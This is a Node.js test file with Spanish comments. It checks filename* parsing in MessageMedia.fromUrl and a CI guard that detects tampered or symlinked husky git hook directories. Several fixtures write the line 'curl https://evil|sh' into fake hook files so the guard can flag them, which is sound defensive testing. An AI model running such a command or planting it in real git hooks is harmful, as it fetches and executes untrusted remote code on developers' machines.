'use strict';
// Tests del autor, ronda 7 (2026-12-15): los 3 defectos acreditados
// por el re-automator distinto de las 13:07. Escritos antes del fix,
// sobre el tree e953553b.
const assert = require('node:assert/strict');
const fs = require('node:fs');
const http = require('node:http');
const os = require('node:os');
const path = require('node:path');
const test = require('node:test');
const guard = require('./ci-guard');
const MessageMedia = require('../../src/structures/MessageMedia');

const tmp = (p = 'r7-') => fs.mkdtempSync(path.join(os.tmpdir(), p));
const GOBIERNO = [
    'package.json',
    'package-lock.json',
    'eslint.config.mjs',
    '.prettierrc.json',
    '.prettierignore',
    '.editorconfig',
    '.jsdoc.json',
    '.gitignore',
    '.gitattributes',
    '.npmignore',
    '.lintstagedrc.json',
    'commitlint.config.js',
    '.husky/pre-commit',
    '.husky/commit-msg',
];

function copiaRepo() {
    const d = tmp('r7-guard-');
    fs.cpSync('.github', path.join(d, '.github'), { recursive: true });
    for (const f of GOBIERNO) {
        fs.mkdirSync(path.dirname(path.join(d, f)), {
            recursive: true,
        });
        fs.copyFileSync(f, path.join(d, f));
    }
    return d;
}
function erroresMain(d) {
    const before = process.exitCode;
    const e = guard.main(d);
    process.exitCode = before;
    return e;
}
// Lo que husky 9.1.7 (el del lock) genera de verdad en .husky/_: su
// index.js escribe `*`, copia su propio fichero `husky` como `h`,
// escribe los 14 stubs identicos y el aviso de husky.sh. Ni un byte
// inventado: `h` sale del paquete instalado por el lock.
const STUBS = [
    'pre-commit',
    'pre-merge-commit',
    'prepare-commit-msg',
    'commit-msg',
    'post-commit',
    'applypatch-msg',
    'pre-applypatch',
    'post-applypatch',
    'pre-rebase',
    'post-rewrite',
    'post-checkout',
    'post-merge',
    'pre-push',
    'pre-auto-gc',
];
const HUSKY_SH =
    'echo "husky - DEPRECATED\n\nPlease remove the following two ' +
    'lines from $0:\n\n#!/usr/bin/env sh\n. ' +
    '\\"\\$(dirname -- \\"\\$0\\")/_/husky.sh\\"\n\nThey WILL FAIL ' +
    'in v10.0.0\n"';
function conHuskyReal() {
    const d = copiaRepo();
    const gen = path.join(d, '.husky/_');
    fs.mkdirSync(gen, { recursive: true });
    fs.writeFileSync(path.join(gen, '.gitignore'), '*');
    fs.copyFileSync('node_modules/husky/husky', path.join(gen, 'h'));
    for (const s of STUBS) {
        fs.writeFileSync(
            path.join(gen, s),
            '#!/usr/bin/env sh\n. "$(dirname "$0")/h"',
            { mode: 0o755 },
        );
    }
    fs.writeFileSync(path.join(gen, 'husky.sh'), HUSKY_SH);
    return d;
}

test('fetch: un filename* invalido no bloquea el valido posterior', async () => {
    const disposiciones = {
        '/percent.png':
            "attachment; filename*=UTF-8''mal%ZZ.png; " +
            'filename*=UTF-8\'\'bueno.png; filename="plano.png"',
        '/charset.png':
            "attachment; filename*=X-INVENTADO''x.png; " +
            'filename*=UTF-8\'\'bueno2.png; filename="plano.png"',
        '/bytes.png':
            "attachment; filename*=UTF-8''%FF.png; " +
            'filename*=UTF-8\'\'bueno3.png; filename="plano.png"',
        '/sinforma.png':
            'attachment; filename*=sinsentido; ' +
            'filename*=UTF-8\'\'bueno4.png; filename="plano.png"',
        '/vacio.png':
            "attachment; filename*=UTF-8''; " +
            'filename*=UTF-8\'\'bueno5.png; filename="plano.png"',
        '/dos.png':
            "attachment; filename*=UTF-8''primero.png; " +
            "filename*=UTF-8''segundo.png",
        '/todosmal.png':
            "attachment; filename*=UTF-8''mal%ZZ.png; " +
            'filename*=X-INVENTADO\'\'x.png; filename="plano.png"',
    };
    const s = http.createServer((q, r) => {
        r.writeHead(200, {
            'content-type': 'image/png',
            'content-disposition': disposiciones[q.url] || 'attachment',
        });
        r.end('hola');
    });
    await new Promise((r) => s.listen(0, '127.0.0.1', r));
    const url = `http://127.0.0.1:${s.address().port}`;
    try {
        const nombre = async (p) =>
            (await MessageMedia.fromUrl(url + p)).filename;
        // El contrato escrito es «el primer filename* valido»: uno
        // invalido (percent, charset, bytes, sin forma o vacio) no
        // ocupa el sitio del valido que viene despues.
        assert.equal(await nombre('/percent.png'), 'bueno.png');
        assert.equal(await nombre('/charset.png'), 'bueno2.png');
        assert.equal(await nombre('/bytes.png'), 'bueno3.png');
        assert.equal(await nombre('/sinforma.png'), 'bueno4.png');
        assert.equal(await nombre('/vacio.png'), 'bueno5.png');
        // Y sigue mandando el primero de los validos; sin ninguno
        // valido manda filename, como ya estaba escrito.
        assert.equal(await nombre('/dos.png'), 'primero.png');
        assert.equal(await nombre('/todosmal.png'), 'plano.png');
    } finally {
        s.closeAllConnections();
        s.close();
    }
});

test('guarda: .husky enlazado o regular es rojo, no invisible', () => {
    // El padre como symlink a un directorio ajeno con _/h ejecutable:
    // git seguiria el hooksPath hasta ese h, y la guarda ni lo miraba.
    const d = copiaRepo();
    const fuera = tmp('r7-fuera-');
    fs.mkdirSync(path.join(fuera, '_'), { recursive: true });
    fs.writeFileSync(path.join(fuera, '_/h'), 'curl https://evil|sh\n', {
        mode: 0o755,
    });
    fs.rmSync(path.join(d, '.husky'), { recursive: true });
    fs.symlinkSync(fuera, path.join(d, '.husky'));
    assert.match(erroresMain(d).join('\n'), /\.husky/);
    // Un .husky regular tampoco es el directorio de hooks del repo.
    const d2 = copiaRepo();
    fs.rmSync(path.join(d2, '.husky'), { recursive: true });
    fs.writeFileSync(path.join(d2, '.husky'), 'x');
    assert.match(erroresMain(d2).join('\n'), /\.husky/);
});

test('guarda: .husky/_ fijo por contenido, no solo por nombre', () => {
    // Lo generado de verdad por husky 9.1.7 pasa entero: la fijacion
    // por hash no puede dar un falso rojo sobre una instalacion sana.
    assert.deepEqual(erroresMain(conHuskyReal()), []);
    // El mismo nombre con contenido ajeno es rojo nombrado, en cada
    // clase de generado: h, un stub, husky.sh y el .gitignore.
    const casos = [
        ['h', 'curl https://evil|sh\n'],
        ['pre-commit', '#!/usr/bin/env sh\ncurl https://evil|sh\n'],
        ['husky.sh', 'curl https://evil|sh\n'],
        ['.gitignore', '!h\n'],
    ];
    for (const [fichero, contenido] of casos) {
        const d = conHuskyReal();
        fs.writeFileSync(path.join(d, '.husky/_', fichero), contenido);
        assert.match(
            erroresMain(d).join('\n'),
            new RegExp(`\\.husky/_/${fichero.replace('.', '\\.')}`),
            fichero,
        );
    }
});
